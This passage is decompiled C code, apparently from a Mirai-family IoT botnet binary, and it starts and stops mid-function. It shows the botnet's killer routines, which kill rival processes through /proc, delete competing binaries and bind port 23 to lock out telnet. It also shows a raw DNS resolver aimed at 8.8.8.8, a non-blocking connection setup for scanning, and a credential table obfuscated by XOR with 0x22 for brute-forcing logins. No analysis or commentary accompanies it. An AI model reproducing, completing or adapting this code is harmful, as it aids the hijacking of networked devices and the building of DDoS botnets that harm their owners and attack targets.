          do {
            iVar5 = util_fdgets(&local_2230,0x200,iVar4);
            if (iVar5 == 0) goto LAB_00017e64;
            uVar12 = local_2230 & 0xff;
            if (uVar12 == 0 || uVar12 == 0x3a) {
              iVar5 = 0;
            }
            else {
              pbVar14 = (byte *)&local_2230;
              iVar5 = 0;
              do {
                pbVar14 = pbVar14 + 1;
                uVar12 = (uint)*pbVar14;
                iVar5 = iVar5 + 1;
              } while (uVar12 != 0 && uVar12 != 0x3a);
            }
          } while (uVar12 == 0);
          iVar11 = iVar5 + 2;
          if ((local_222c[iVar5 + -2] & 0xdf) != 0) {
            pbVar14 = local_222c + iVar5 + -2;
            do {
              pbVar14 = pbVar14 + 1;
              iVar11 = iVar11 + 1;
            } while ((*pbVar14 & 0xdf) != 0);
          }
          local_222c[iVar11 + -4] = 0;
          uVar6 = util_strlen(local_222c + iVar5 + -2);
          iVar5 = util_stristr(local_222c + iVar5 + -2,uVar6,&local_2240);
        } while (iVar5 == -1);
        bVar10 = false;
        iVar5 = iVar11 + 1;
        pbVar14 = local_222c + iVar11 + -2;
        bVar2 = false;
        iVar11 = 0;
        do {
          bVar1 = *pbVar14;
          iVar13 = iVar5;
          while( true ) {
            iVar5 = iVar13 + 1;
            if (bVar1 == 0) {
              if (bVar10) goto LAB_00017e28;
              goto LAB_00017cec;
            }
            pbVar14 = pbVar14 + 1;
            if (bVar1 == 9 || bVar1 == 0x20) break;
            bVar3 = false;
            if ((!bVar2) || (iVar11 = iVar11 + 1, bVar2 = bVar3, iVar11 != 1)) goto LAB_00017df4;
            bVar1 = *pbVar14;
            iVar13 = iVar5;
            if (*pbVar14 == 0x41) {
              bVar10 = true;
            }
          }
          bVar2 = true;
LAB_00017df4:
        } while (iVar11 != 7);
      } while (!bVar10);
      if ((bVar1 & 0xdf) != 0) {
        pbVar14 = local_222c + iVar13 + -3;
        do {
          pbVar14 = pbVar14 + 1;
          iVar5 = iVar5 + 1;
        } while ((*pbVar14 & 0xdf) != 0);
      }
LAB_00017e28:
      local_222c[iVar5 + -4] = 0;
      iVar5 = util_strlen(local_222c + iVar13 + -3);
    } while (0xf < iVar5);
    util_strcpy(&local_2250,local_222c + iVar13 + -3);
LAB_00017e64:
    local_2254 = &local_2250;
    close(iVar4);
    iVar4 = util_strlen(local_2254);
    if (iVar4 != 0) {
      pcVar7 = (char *)table_retrieve_val(6,0);
      __dirp = opendir(pcVar7);
      if (__dirp == (DIR *)0x0) {
        iVar4 = 0;
      }
      else {
        iVar4 = 0;
LAB_00017ea0:
        pdVar8 = readdir(__dirp);
        if (pdVar8 != (dirent *)0x0) {
          while( true ) {
            if (iVar4 != 0) {
              iVar4 = 1;
              goto LAB_000180c8;
            }
            if (9 < (byte)pdVar8->d_name[0] - 0x30) break;
            uVar6 = table_retrieve_val(6,0);
            pcVar7 = pdVar8->d_name;
            util_strcpy(local_202c,uVar6);
            iVar5 = util_strlen(local_202c);
            util_strcpy(local_202c + iVar5,pcVar7);
            iVar5 = util_strlen(local_202c);
            uVar6 = table_retrieve_val(7,0);
            util_strcpy(local_202c + iVar5,uVar6);
            sVar9 = readlink(local_202c,local_102c,0x1000);
            if (sVar9 == -1) break;
            uVar6 = table_retrieve_val(6,0);
            util_strcpy(local_202c,uVar6);
            iVar5 = util_strlen(local_202c);
            util_strcpy(local_202c + iVar5,pcVar7);
            iVar5 = util_strlen(local_202c);
            uVar6 = table_retrieve_val(9,0);
            util_strcpy(local_202c + iVar5,uVar6);
            __dirp_00 = opendir(local_202c);
            if (__dirp_00 == (DIR *)0x0) break;
LAB_00017fa0:
            pdVar8 = readdir(__dirp_00);
            if (pdVar8 != (dirent *)0x0) {
              while( true ) {
                if (iVar4 != 0) goto LAB_000180ac;
                util_zero(local_102c,0x1000);
                uVar6 = table_retrieve_val(6,0);
                util_strcpy(local_202c,uVar6);
                iVar5 = util_strlen(local_202c);
                util_strcpy(local_202c + iVar5,pcVar7);
                iVar5 = util_strlen(local_202c);
                uVar6 = table_retrieve_val(9,0);
                util_strcpy(local_202c + iVar5,uVar6);
                iVar5 = util_strlen(local_202c);
                util_strcpy(local_202c + iVar5,&DAT_000801cc);
                iVar5 = util_strlen(local_202c);
                util_strcpy(local_202c + iVar5,pdVar8->d_name);
                sVar9 = readlink(local_202c,local_102c,0x1000);
                if (sVar9 == -1) break;
                uVar6 = util_strlen(local_102c);
                iVar5 = util_stristr(local_102c,uVar6,local_2254);
                if (iVar5 == -1) break;
                __pid = util_atoi(pcVar7,10);
                kill(__pid,9);
                pdVar8 = readdir(__dirp_00);
                iVar4 = 1;
                if (pdVar8 == (dirent *)0x0) goto LAB_000180ac;
              }
              goto LAB_00017fa0;
            }
LAB_000180ac:
            closedir(__dirp_00);
            pdVar8 = readdir(__dirp);
            if (pdVar8 == (dirent *)0x0) goto LAB_000180c8;
          }
          goto LAB_00017ea0;
        }
LAB_000180c8:
        closedir(__dirp);
      }
      sleep(1);
    }
    table_lock_val(6);
    table_lock_val(7);
    table_lock_val(9);
  }
  if (local_2c == *DAT_00018184) {
    return iVar4;
  }
  __stack_chk_fail();
}

// Function: killer_init @ 00018188

void killer_init(void)

{
  bool bVar1;
  int iVar2;
  undefined4 uVar3;
  __pid_t _Var4;
  int iVar5;
  int iVar6;
  ssize_t sVar7;
  DIR *__dirp;
  dirent *pdVar8;
  long __pid;
  int iVar9;
  int iVar10;
  int iVar11;
  time_t tVar12;
  char *extraout_r2;
  int iVar13;
  char *pcVar14;
  char *pcVar15;
  uint uVar16;
  char *pcVar17;
  long lVar18;
  int local_20e4;
  time_t local_20e0;
  int local_20d0;
  int local_20cc;
  int local_20c8;
  int local_20c4;
  int local_20c0;
  sockaddr local_20bc;
  char acStack_20ac [64];
  undefined1 auStack_206c [64];
  char acStack_202c [4096];
  char acStack_102c [4096];
  int local_2c;
  
  local_2c = *DAT_000188a4;
  local_20e0 = time((time_t *)0x0);
  killer_pid = fork();
  uVar16 = (uint)(0 < killer_pid || killer_pid == -1);
  if (uVar16 == 0) {
    local_20bc.sa_family = 2;
    local_20bc.sa_data._2_4_ = uVar16;
    killer_kill_by_port(0x1700);
    local_20bc.sa_data[0] = '\0';
    local_20bc.sa_data[1] = '\x17';
    iVar2 = socket(2,1,0);
    if (iVar2 != -1) {
      bind(iVar2,&local_20bc,0x10);
      listen(iVar2,1);
    }
    sleep(5);
    killer_realpath = (char *)malloc(0x1000);
    *killer_realpath = '\0';
    killer_realpath_len = 0;
    table_unlock_val(6);
    table_unlock_val(7);
    uVar3 = table_retrieve_val(6,0);
    iVar2 = util_strcpy(acStack_102c,uVar3);
    pcVar17 = acStack_102c + iVar2;
    _Var4 = getpid();
    uVar3 = util_itoa(_Var4,10,acStack_202c);
    iVar2 = util_strcpy(pcVar17,uVar3);
    uVar3 = table_retrieve_val(7,0);
    iVar5 = util_strcpy(pcVar17 + iVar2,uVar3);
    iVar6 = open(acStack_102c,0);
    if (iVar6 != -1) {
      close(iVar6);
      table_lock_val(6);
      table_lock_val(7);
      sVar7 = readlink(acStack_102c,killer_realpath,0xfff);
      pcVar14 = extraout_r2;
      if (sVar7 != -1) {
        pcVar14 = killer_realpath;
      }
      lVar18 = 400;
      if (sVar7 != -1) {
        pcVar14[sVar7] = '\0';
      }
      local_20e4 = 0;
      util_zero(acStack_102c,pcVar17 + iVar2 + (iVar5 - (int)acStack_102c));
      while( true ) {
        table_unlock_val(6);
        pcVar17 = (char *)table_retrieve_val(6,0);
        __dirp = opendir(pcVar17);
        if (__dirp == (DIR *)0x0) break;
        table_lock_val(6);
        __pid = lVar18;
LAB_000183ac:
        pdVar8 = readdir(__dirp);
        lVar18 = __pid;
        if (pdVar8 != (dirent *)0x0) {
LAB_000183bc:
          __pid = lVar18;
          if ((byte)pdVar8->d_name[0] - 0x30 < 10) {
            pcVar17 = pdVar8->d_name;
            local_20e4 = local_20e4 + 1;
            __pid = strtol(pcVar17,(char **)0x0,10);
            if (__pid <= lVar18) {
              tVar12 = time((time_t *)0x0);
              if (tVar12 - local_20e0 < 0x259) {
                bVar1 = 400 < __pid;
                __pid = lVar18;
                if ((bVar1) &&
                   (((uint)(local_20e4 * -0x33333333) >> 1 | local_20e4 * -0x80000000) < 0x1999999a)
                   ) goto LAB_000186c4;
              }
              else {
                __pid = 400;
              }
              goto LAB_000183ac;
            }
            local_20e0 = time((time_t *)0x0);
            table_unlock_val(6);
            table_unlock_val(7);
            uVar3 = table_retrieve_val(6,0);
            iVar2 = util_strcpy(acStack_20ac,uVar3);
            iVar5 = util_strcpy(acStack_20ac + iVar2,pcVar17);
            uVar3 = table_retrieve_val(7,0);
            util_strcpy(acStack_20ac + iVar2 + iVar5,uVar3);
            uVar3 = table_retrieve_val(6,0);
            iVar2 = util_strcpy(auStack_206c,uVar3);
            iVar5 = util_strcpy(auStack_206c + iVar2,pcVar17);
            uVar3 = table_retrieve_val(0xb,0);
            util_strcpy(auStack_206c + iVar2 + iVar5,uVar3);
            table_lock_val(6);
            table_lock_val(7);
            sVar7 = readlink(acStack_20ac,acStack_202c,0xfff);
            if (sVar7 != -1) {
              acStack_202c[sVar7] = '\0';
              table_unlock_val(10);
              uVar3 = table_retrieve_val(10,0);
              iVar2 = util_stristr(acStack_202c,sVar7 + -1,uVar3);
              if (iVar2 != -1) {
                unlink(acStack_202c);
                kill(__pid,9);
              }
              table_lock_val(10);
              _Var4 = getpid();
              if (((_Var4 == __pid) || (_Var4 = getppid(), _Var4 == __pid)) ||
                 (iVar2 = util_strcmp(acStack_202c,killer_realpath), iVar2 != 0)) goto LAB_000183ac;
              iVar2 = open(acStack_202c,0);
              if (iVar2 == -1) {
                kill(__pid,9);
              }
              close(iVar2);
            }
            iVar2 = open(acStack_20ac,0);
            if (iVar2 != -1) {
              table_unlock_val(0xc);
              table_unlock_val(0xd);
              table_unlock_val(0xe);
              table_unlock_val(0xf);
              table_unlock_val(0x10);
              iVar5 = table_retrieve_val(0xc,&local_20d0);
              iVar6 = table_retrieve_val(0xd,&local_20cc);
              iVar9 = table_retrieve_val(0xe,&local_20c8);
              iVar10 = table_retrieve_val(0xf,&local_20c4);
              iVar11 = table_retrieve_val(0x10,&local_20c0);
              while (sVar7 = read(iVar2,acStack_102c,0x1000), 0 < sVar7) {
                if (local_20d0 <= sVar7) {
                  iVar13 = 0;
                  pcVar17 = acStack_102c;
                  do {
                    pcVar14 = pcVar17 + 1;
                    if (*pcVar17 == *(char *)(iVar5 + iVar13)) {
                      iVar13 = iVar13 + 1;
                      if (local_20d0 == iVar13) goto LAB_0001866c;
                    }
                    else {
                      iVar13 = 0;
                    }
                    pcVar17 = pcVar14;
                  } while (pcVar14 != acStack_102c + sVar7);
                }
                if (local_20cc <= sVar7) {
                  pcVar14 = acStack_102c + sVar7;
                  iVar13 = 0;
                  pcVar17 = acStack_102c;
                  do {
                    while (pcVar15 = pcVar17 + 1, *pcVar17 == *(char *)(iVar6 + iVar13)) {
                      iVar13 = iVar13 + 1;
                      if (local_20cc == iVar13) goto LAB_0001866c;
                      pcVar17 = pcVar15;
                      if (pcVar15 == pcVar14) goto LAB_00018734;
                    }
                    iVar13 = 0;
                    pcVar17 = pcVar15;
                  } while (pcVar15 != pcVar14);
                }
LAB_00018734:
                if (local_20c8 <= sVar7) {
                  pcVar14 = acStack_102c + sVar7;
                  iVar13 = 0;
                  pcVar17 = acStack_102c;
                  do {
                    while (pcVar15 = pcVar17 + 1, *pcVar17 == *(char *)(iVar9 + iVar13)) {
                      iVar13 = iVar13 + 1;
                      if (local_20c8 == iVar13) goto LAB_0001866c;
                      pcVar17 = pcVar15;
                      if (pcVar15 == pcVar14) goto LAB_00018780;
                    }
                    iVar13 = 0;
                    pcVar17 = pcVar15;
                  } while (pcVar15 != pcVar14);
                }
LAB_00018780:
                if (local_20c4 <= sVar7) {
                  pcVar14 = acStack_102c + sVar7;
                  iVar13 = 0;
                  pcVar17 = acStack_102c;
                  do {
                    while (pcVar15 = pcVar17 + 1, *pcVar17 == *(char *)(iVar10 + iVar13)) {
                      iVar13 = iVar13 + 1;
                      if (local_20c4 == iVar13) goto LAB_0001866c;
                      pcVar17 = pcVar15;
                      if (pcVar14 == pcVar15) goto LAB_000187cc;
                    }
                    iVar13 = 0;
                    pcVar17 = pcVar15;
                  } while (pcVar14 != pcVar15);
                }
LAB_000187cc:
                if (local_20c0 <= sVar7) {
                  iVar13 = 0;
                  pcVar17 = acStack_102c;
                  do {
                    pcVar14 = pcVar17 + 1;
                    if (*pcVar17 == *(char *)(iVar11 + iVar13)) {
                      iVar13 = iVar13 + 1;
                      if (local_20c0 == iVar13) goto LAB_0001866c;
                    }
                    else {
                      iVar13 = 0;
                    }
                    pcVar17 = pcVar14;
                  } while (acStack_102c + sVar7 != pcVar14);
                }
              }
              table_lock_val(0xc);
              table_lock_val(0xd);
              table_lock_val(0xe);
              table_lock_val(0xf);
              table_lock_val(0x10);
              close(iVar2);
            }
            goto LAB_000186a8;
          }
          goto LAB_000183ac;
        }
LAB_000186dc:
        closedir(__dirp);
      }
    }
  }
  if (local_2c != *DAT_000188a4) {
    __stack_chk_fail();
  }
  return;
LAB_0001866c:
  table_lock_val(0xc);
  table_lock_val(0xd);
  table_lock_val(0xe);
  table_lock_val(0xf);
  table_lock_val(0x10);
  close(iVar2);
  kill(__pid,9);
LAB_000186a8:
  util_zero(acStack_20ac,0x40);
  util_zero(auStack_206c,0x40);
  lVar18 = __pid;
LAB_000186c4:
  sleep(1);
  pdVar8 = readdir(__dirp);
  if (pdVar8 == (dirent *)0x0) goto LAB_000186dc;
  goto LAB_000183bc;
}

// Function: rand_init @ 000188a8

void rand_init(void)

{
  uint uVar1;
  uint uVar2;
  
  x = time((time_t *)0x0);
  uVar1 = getpid();
  uVar2 = getppid();
  y = uVar1 ^ uVar2;
  z = clock();
  w = uVar1 ^ uVar2 ^ z;
  return;
}

// Function: rand_next @ 000188e8

void rand_next(void)

{
  uint uVar1;
  
  uVar1 = x;
  x = y;
  uVar1 = uVar1 ^ uVar1 << 0xb;
  y = z;
  z = w;
  w = w ^ w >> 0x13 ^ uVar1 ^ uVar1 >> 8;
  return;
}

// Function: rand_str @ 00018920

void rand_str(uint *param_1,int param_2)

{
  bool bVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  
  if (param_2 < 1) {
    return;
  }
  bVar1 = false;
  uVar4 = w;
  uVar2 = z;
  uVar5 = x;
  uVar6 = y;
  while( true ) {
    uVar3 = uVar2;
    uVar2 = uVar4;
    uVar4 = uVar5 ^ uVar5 << 0xb;
    if (param_2 < 4) {
      uVar4 = uVar5 ^ uVar5 << 0xb;
      if (param_2 == 1) {
        if (bVar1) {
          z = uVar3;
          x = uVar5;
          w = uVar2;
          y = uVar6;
        }
        uVar4 = x ^ x << 0xb;
        uVar4 = w ^ w >> 0x13 ^ uVar4 ^ uVar4 >> 8;
        x = y;
        y = z;
        z = w;
        w = uVar4;
        *(char *)param_1 = (char)uVar4;
        return;
      }
      param_2 = param_2 + -2;
      uVar4 = uVar2 ^ uVar2 >> 0x13 ^ uVar4 ^ uVar4 >> 8;
      *(short *)param_1 = (short)uVar4;
      param_1 = (uint *)((int)param_1 + 2);
    }
    else {
      param_2 = param_2 + -4;
      uVar4 = uVar2 ^ uVar2 >> 0x13 ^ uVar4 ^ uVar4 >> 8;
      *param_1 = uVar4;
      param_1 = param_1 + 1;
    }
    if (param_2 == 0) break;
    bVar1 = true;
    uVar5 = uVar6;
    uVar6 = uVar3;
  }
  z = uVar2;
  w = uVar4;
  y = uVar3;
  x = uVar6;
  return;
}

// Function: rand_alphastr @ 00018a0c

void rand_alphastr(char *param_1,int param_2)

{
  uint uVar1;
  uint uVar2;
  char local_40 [32];
  undefined1 local_20;
  int local_1c;
  
  local_1c = *DAT_00018b44;
  local_40._0_4_ = s_abcdefghijklmnopqrstuvw012345678_0007d208._0_4_;
  local_40._4_4_ = s_abcdefghijklmnopqrstuvw012345678_0007d208._4_4_;
  local_40._8_4_ = s_abcdefghijklmnopqrstuvw012345678_0007d208._8_4_;
  local_40._12_4_ = s_abcdefghijklmnopqrstuvw012345678_0007d208._12_4_;
  local_40._16_4_ = s_abcdefghijklmnopqrstuvw012345678_0007d208._16_4_;
  local_40._20_4_ = s_abcdefghijklmnopqrstuvw012345678_0007d208._20_4_;
  local_40._24_4_ = s_abcdefghijklmnopqrstuvw012345678_0007d208._24_4_;
  local_40._28_4_ = s_abcdefghijklmnopqrstuvw012345678_0007d208._28_4_;
  local_20 = (undefined1)ram0x0007d228;
  uVar2 = y;
  uVar1 = x;
  if (0 < param_2) {
    do {
      y = z;
      z = w;
      x = uVar2;
      uVar1 = uVar1 ^ uVar1 << 0xb;
      uVar2 = uVar1 ^ z >> 0x13 ^ z;
      w = uVar2 ^ uVar1 >> 8;
      if (param_2 < 4) {
        param_2 = param_2 + -1;
        *param_1 = (char)w + (char)(w / 0x21) * -0x21;
        param_1 = param_1 + 1;
      }
      else {
        param_2 = param_2 + -4;
        *(uint *)param_1 =
             CONCAT13(local_40[uVar2 >> 0x1b],
                      CONCAT12(local_40[(w << 8) >> 0x1b],
                               CONCAT11(local_40[(w << 0x10) >> 0x1b],local_40[(w << 0x18) >> 0x1b])
                              ));
        param_1 = param_1 + 4;
      }
      uVar2 = y;
      uVar1 = x;
    } while (param_2 != 0);
  }
  if (local_1c == *DAT_00018b44) {
    return;
  }
  __stack_chk_fail();
}

// Function: resolv_domain_to_hostname @ 00018b48

void resolv_domain_to_hostname(char *param_1,char *param_2)

{
  char cVar1;
  int iVar2;
  char cVar3;
  char *pcVar4;
  char *pcVar5;
  char *pcVar7;
  char *pcVar6;
  
  pcVar7 = param_1 + 1;
  iVar2 = util_strlen(param_2);
  if (-1 < iVar2) {
    cVar3 = '\0';
    pcVar4 = pcVar7;
    pcVar6 = param_2;
    do {
      pcVar5 = pcVar6 + 1;
      cVar1 = *pcVar6;
      if (cVar1 == '\0' || cVar1 == '.') {
        *param_1 = cVar3;
        param_1 = pcVar4;
        cVar3 = '\0';
      }
      else {
        *pcVar4 = cVar1;
        cVar3 = cVar3 + '\x01';
      }
      pcVar4 = pcVar4 + 1;
      pcVar6 = pcVar5;
    } while (param_2 + iVar2 + 1 != pcVar5);
    pcVar7 = pcVar7 + iVar2 + 1;
  }
  *pcVar7 = '\0';
  return;
}

// Function: resolv_lookup @ 00018bbc

byte * resolv_lookup(char *param_1)

{
  char cVar1;
  byte bVar2;
  bool bVar3;
  byte *__ptr;
  int iVar4;
  int iVar5;
  uint uVar6;
  ssize_t sVar7;
  uint uVar8;
  void *pvVar9;
  char cVar10;
  ushort uVar11;
  short sVar12;
  char *pcVar13;
  char *pcVar14;
  uint uVar15;
  byte *pbVar16;
  char *pcVar17;
  int iVar19;
  undefined4 uVar20;
  byte *pbVar21;
  byte abStackY_c82c [46932];
  char *local_10d0;
  timeval local_10c4;
  sockaddr local_10bc;
  fd_set fStack_10ac;
  undefined2 local_102c;
  undefined2 local_102a;
  undefined2 local_1028;
  char local_1020;
  char local_101f [2035];
  ushort local_82c [6];
  char acStack_820 [5];
  byte abStack_81b [2031];
  int local_2c;
  char *pcVar18;
  
  local_2c = *DAT_00019084;
  __ptr = (byte *)calloc(1,8);
  iVar4 = util_strlen(param_1);
  if (iVar4 < 0) {
    pcVar14 = local_101f;
  }
  else {
    pcVar14 = &local_1020;
    cVar10 = '\0';
    pcVar13 = local_101f;
    pcVar18 = param_1;
    do {
      pcVar17 = pcVar18 + 1;
      cVar1 = *pcVar18;
      if (cVar1 == '\0' || cVar1 == '.') {
        *pcVar14 = cVar10;
        cVar10 = '\0';
        pcVar14 = pcVar13;
      }
      else {
        cVar10 = cVar10 + '\x01';
        *pcVar13 = cVar1;
      }
      pcVar13 = pcVar13 + 1;
      pcVar18 = pcVar17;
    } while (param_1 + iVar4 + 1 != pcVar17);
    pcVar14 = local_101f + iVar4 + 1;
  }
  local_10d0 = &local_1020;
  *pcVar14 = '\0';
  iVar4 = util_strlen(local_10d0);
  local_10bc.sa_family = 0;
  local_10bc.sa_data[0] = '\0';
  local_10bc.sa_data[1] = '\0';
  local_10bc.sa_data[2] = '\0';
  local_10bc.sa_data[3] = '\0';
  local_10bc.sa_data[4] = '\0';
  local_10bc.sa_data[5] = '\0';
  iVar19 = 5;
  local_10bc.sa_data[6] = '\0';
  local_10bc.sa_data[7] = '\0';
  local_10bc.sa_data[8] = '\0';
  local_10bc.sa_data[9] = '\0';
  local_10bc.sa_data[10] = '\0';
  local_10bc.sa_data[0xb] = '\0';
  local_10bc.sa_data[0xc] = '\0';
  local_10bc.sa_data[0xd] = '\0';
  iVar5 = util_strlen(local_10d0);
  uVar6 = rand_next();
  uVar15 = (uint)((ulonglong)uVar6 * 0x800080008001 >> 0x2f);
  util_zero(&local_10bc,0x10,(int)((ulonglong)uVar6 * 0x80008001));
  local_102c = (undefined2)uVar15;
  local_10bc.sa_data[2] = '\b';
  local_10bc.sa_data[3] = '\b';
  local_10bc.sa_data[4] = '\b';
  local_10bc.sa_data[5] = '\b';
  local_10bc.sa_family = 2;
  local_10bc.sa_data[0] = '\0';
  local_10bc.sa_data[1] = '5';
  local_102a = 1;
  local_1028 = 0x100;
  pcVar14 = local_101f + iVar4;
  pcVar14[0] = '\0';
  pcVar14[1] = '\x01';
  pcVar14[2] = '\0';
  pcVar14[3] = '\x01';
  do {
    while (uVar6 = socket(2,2,0), uVar6 == 0xffffffff) {
      sleep(1);
      iVar19 = iVar19 + -1;
      if (iVar19 == 0) {
LAB_00018e50:
        close(uVar6);
        pbVar21 = __ptr;
        if (*__ptr == 0) {
          if (*(void **)(__ptr + 4) != (void *)0x0) {
            free(*(void **)(__ptr + 4));
          }
          pbVar21 = (byte *)0x0;
          free(__ptr);
        }
        if (local_2c == *DAT_00019084) {
          return pbVar21;
        }
        __stack_chk_fail();
      }
    }
    iVar4 = connect(uVar6,&local_10bc,0x10);
    if ((iVar4 == -1) || (sVar7 = send(uVar6,&local_102c,iVar5 + 0x11,0x4000), sVar7 == -1)) {
      sleep(1);
    }
    else {
      uVar8 = fcntl(3,uVar6,0);
      fcntl(4,uVar6,uVar8 | 0x800);
      memset(&fStack_10ac,0,0x80);
      iVar4 = __fdelt_chk(uVar6);
      local_10c4.tv_usec = 0;
      uVar8 = 1 << (uVar6 & 0x1f);
      fStack_10ac.fds_bits[iVar4] = fStack_10ac.fds_bits[iVar4] | uVar8;
      local_10c4.tv_sec = 5;
      iVar4 = select(uVar6 + 1,&fStack_10ac,(fd_set *)0x0,(fd_set *)0x0,&local_10c4);
      if (iVar4 == -1) goto LAB_00018e50;
      if (iVar4 != 0) {
        iVar4 = __fdelt_chk(uVar6);
        if ((uVar8 & fStack_10ac.fds_bits[iVar4]) == 0) goto LAB_00018e50;
        uVar8 = recvfrom(uVar6,local_82c,0x800,0x4000,(sockaddr *)0x0,(socklen_t *)0x0);
        iVar4 = util_strlen(local_10d0);
        if (iVar4 + 0x11U <= uVar8) {
          local_10d0 = acStack_820;
          iVar4 = util_strlen(local_10d0);
          if (((uint)local_82c[0] == (uVar15 & 0xffff)) && (local_82c[3] != 0)) {
            uVar11 = local_82c[3] << 8 | local_82c[3] >> 8;
            sVar12 = uVar11 - 1;
            if (uVar11 != 0) {
              pbVar21 = abStack_81b + iVar4;
              do {
                uVar15 = (uint)*pbVar21;
                if (uVar15 == 0) {
                  iVar4 = 1;
                }
                else {
                  iVar4 = 1;
                  bVar3 = false;
                  pbVar16 = pbVar21;
                  do {
                    while (uVar15 < 0xc0) {
                      uVar15 = (uint)pbVar16[1];
                      pbVar16 = pbVar16 + 1;
                      if (!bVar3) {
                        iVar4 = iVar4 + 1;
                      }
                      if (uVar15 == 0) goto LAB_00018f58;
                    }
                    bVar3 = true;
                    pbVar16 = (byte *)((int)local_82c + (uint)pbVar16[1] + uVar15 * 0x100 + -0xc000)
                    ;
                    uVar15 = (uint)*pbVar16;
                  } while (uVar15 != 0);
LAB_00018f58:
                  if (bVar3) {
                    iVar4 = iVar4 + 1;
                  }
                }
                if ((*(short *)(pbVar21 + iVar4) == 0x100) &&
                   (*(short *)(pbVar21 + iVar4 + 2) == 0x100)) {
                  uVar8 = (*(ushort *)(pbVar21 + iVar4 + 8) & 0xff) << 8 |
                          (uint)(*(ushort *)(pbVar21 + iVar4 + 8) >> 8);
                  if (uVar8 == 4) {
                    bVar2 = *__ptr;
                    uVar20 = *(undefined4 *)(pbVar21 + iVar4 + 10);
                    iVar5 = bVar2 + 1;
                    pvVar9 = realloc(*(void **)(__ptr + 4),iVar5 * 4);
                    *__ptr = (byte)iVar5;
                    *(undefined4 *)((int)pvVar9 + (uint)bVar2 * 4) = uVar20;
                    *(void **)(__ptr + 4) = pvVar9;
                  }
                }
                else {
                  uVar15 = (uint)pbVar21[iVar4 + 10];
                  if (uVar15 == 0) {
                    uVar8 = 1;
                  }
                  else {
                    uVar8 = 1;
                    bVar3 = false;
                    pbVar16 = pbVar21 + iVar4 + 10;
                    do {
                      while (uVar15 < 0xc0) {
                        uVar15 = (uint)pbVar16[1];
                        pbVar16 = pbVar16 + 1;
                        if (!bVar3) {
                          uVar8 = uVar8 + 1;
                        }
                        if (uVar15 == 0) goto LAB_00018fe0;
                      }
                      bVar3 = true;
                      pbVar16 = (byte *)((int)local_82c +
                                        (uint)pbVar16[1] + uVar15 * 0x100 + -0xc000);
                      uVar15 = (uint)*pbVar16;
                    } while (uVar15 != 0);
LAB_00018fe0:
                    if (bVar3) {
                      uVar8 = uVar8 + 1;
                    }
                  }
                }
                pbVar21 = pbVar21 + iVar4 + 10 + uVar8;
                sVar12 = sVar12 + -1;
              } while (sVar12 != -1);
            }
            goto LAB_00018e50;
          }
        }
      }
    }
    if (iVar19 == 1) goto LAB_00018e50;
    iVar19 = iVar19 + -1;
    close(uVar6);
  } while( true );
}

// Function: resolv_entries_free @ 00019088

void resolv_entries_free(void *param_1)

{
  if (param_1 == (void *)0x0) {
    return;
  }
  if (*(void **)((int)param_1 + 4) != (void *)0x0) {
    free(*(void **)((int)param_1 + 4));
  }
  free(param_1);
  return;
}

// Function: setup_connection.constprop.0 @ 000190b0

void setup_connection_constprop_0(int param_1)

{
  int iVar1;
  uint uVar2;
  sockaddr local_24;
  int local_14;
  
  local_24.sa_family = 0;
  local_24.sa_data[0] = '\0';
  local_24.sa_data[1] = '\0';
  local_24.sa_data[2] = '\0';
  local_24.sa_data[3] = '\0';
  local_24.sa_data[4] = '\0';
  local_24.sa_data[5] = '\0';
  local_24.sa_data[6] = '\0';
  local_24.sa_data[7] = '\0';
  local_24.sa_data[8] = '\0';
  local_24.sa_data[9] = '\0';
  local_24.sa_data[10] = '\0';
  local_24.sa_data[0xb] = '\0';
  local_24.sa_data[0xc] = '\0';
  local_24.sa_data[0xd] = '\0';
  local_14 = *DAT_00019194;
  iVar1 = socket(2,1,0);
  *(int *)(param_1 + 4) = iVar1;
  if (iVar1 != -1) {
    *(undefined4 *)(param_1 + 0x18) = 0;
    util_zero(param_1 + 0x1c,0x100);
    iVar1 = *(int *)(param_1 + 4);
    uVar2 = fcntl(iVar1,3,0);
    fcntl(iVar1,4,uVar2 | 0x800);
    local_24.sa_data._2_4_ = *(undefined4 *)(param_1 + 0x10);
    *(undefined4 *)(param_1 + 8) = fake_time;
    *(undefined4 *)(param_1 + 0xc) = 1;
    local_24.sa_data._0_2_ = *(undefined2 *)(param_1 + 0x14);
    local_24.sa_family = 2;
    connect(*(int *)(param_1 + 4),&local_24,0x10);
  }
  if (local_14 == *DAT_00019194) {
    return;
  }
  __stack_chk_fail();
}

// Function: add_auth_entry @ 00019198

void add_auth_entry(undefined4 param_1,undefined4 param_2,short param_3)

{
  int iVar1;
  void *pvVar2;
  void *pvVar3;
  uint uVar4;
  uint *puVar5;
  int iVar6;
  uint *puVar7;
  uint uVar8;
  int iVar9;
  uint *puVar10;
  
  pvVar3 = realloc(auth_table,(auth_table_len + 1) * 0x10);
  iVar1 = auth_table_len;
  auth_table = pvVar3;
  uVar4 = util_strlen(param_1);
  puVar5 = (uint *)malloc(uVar4 + 1);
  util_memcpy(puVar5,param_1,uVar4 + 1);
  if (0 < (int)uVar4) {
    if (uVar4 - 1 < 3) {
      uVar8 = 0;
    }
    else {
      puVar10 = puVar5;
      do {
        puVar7 = puVar10 + 1;
        *puVar10 = *puVar10 ^ 0x22222222;
        puVar10 = puVar7;
      } while (puVar7 != (uint *)((int)puVar5 + (uVar4 & 0xfffffffc)));
      uVar8 = uVar4 & 0xfffffffc;
      if (uVar4 == uVar8) goto LAB_00019278;
    }
    *(byte *)((int)puVar5 + uVar8) = *(byte *)((int)puVar5 + uVar8) ^ 0x22;
    iVar6 = uVar8 + 1;
    if (iVar6 < (int)uVar4) {
      iVar9 = uVar8 + 2;
      *(byte *)((int)puVar5 + iVar6) = *(byte *)((int)puVar5 + iVar6) ^ 0x22;
      if (iVar9 < (int)uVar4) {
        *(byte *)((int)puVar5 + iVar9) = *(byte *)((int)puVar5 + iVar9) ^ 0x22;
      }
    }
  }
LAB_00019278:
  *(uint **)((int)pvVar3 + iVar1 * 0x10) = puVar5;
  pvVar3 = auth_table;
  iVar1 = auth_table_len;
  *(char *)((int)auth_table + auth_table_len * 0x10 + 0xc) = (char)uVar4;
  uVar4 = util_strlen(param_2);
  puVar5 = (uint *)malloc(uVar4 + 1);
  util_memcpy(puVar5,param_2,uVar4 + 1);
  if (0 < (int)uVar4) {
    if (uVar4 - 1 < 3) {
      uVar8 = 0;
    }
    else {
      puVar10 = puVar5;
      do {
        puVar7 = puVar10 + 1;
        *puVar10 = *puVar10 ^ 0x22222222;
        puVar10 = puVar7;
